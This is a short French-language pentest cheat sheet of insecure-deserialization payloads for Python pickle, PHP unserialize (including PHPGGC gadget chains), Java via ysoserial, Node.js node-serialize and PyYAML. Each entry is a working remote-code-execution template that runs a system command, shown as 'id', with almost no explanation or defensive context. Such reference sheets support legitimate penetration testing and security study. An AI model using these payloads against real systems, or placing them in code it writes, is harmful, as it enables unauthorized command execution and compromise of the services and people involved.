# Deserialization

> Références complètes : [PayloadsAllTheThings - Insecure Deserialization](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Insecure%20Deserialization) · [HackTricks - Deserialization](https://book.hacktricks.xyz/pentesting-web/deserialization)

## 1. Python (`pickle`)
```python
import pickle, base64, os

class RCE:
    def __reduce__(self):
        return (os.system, ("id",))

print(base64.b64encode(pickle.dumps(RCE())).decode())
```

## 2. PHP (`unserialize`)
- Repérer les formats : `O:4:"User":2:{s:4:"name";s:5:"admin";s:7:"isAdmin";b:1;}`
- Changer type/valeur facilement : `b:1;` (bool true), `i:1;` (int).
- Gadget chains connues : utiliser **PHPGGC** (`./phpggc Laravel/RCE1 system id`).
- Type juggling si `==` dans `__wakeup` / `unserialize` : `i:0;` ou `b:1;`.

## 3. Java (Serialized Objects)
- Signature magique : `AC ED 00 05` (hex) ou `rO0AB` (Base64).
- Génération de gadgets avec **ysoserial** :
```bash
java -jar ysoserial.jar CommonsCollections1 'id' | base64 -w 0
```

## 4. Node.js (`node-serialize`)
```json
{"rce":"_$$ND_FUNC$$_function (){require('child_process').exec('id', function(error, stdout, stderr) { console.log(stdout) });}()"}
```

## 5. YAML (`PyYAML` < 5.1 / `yaml.load`)
```yaml
!!python/object/apply:os.system ["id"]
```
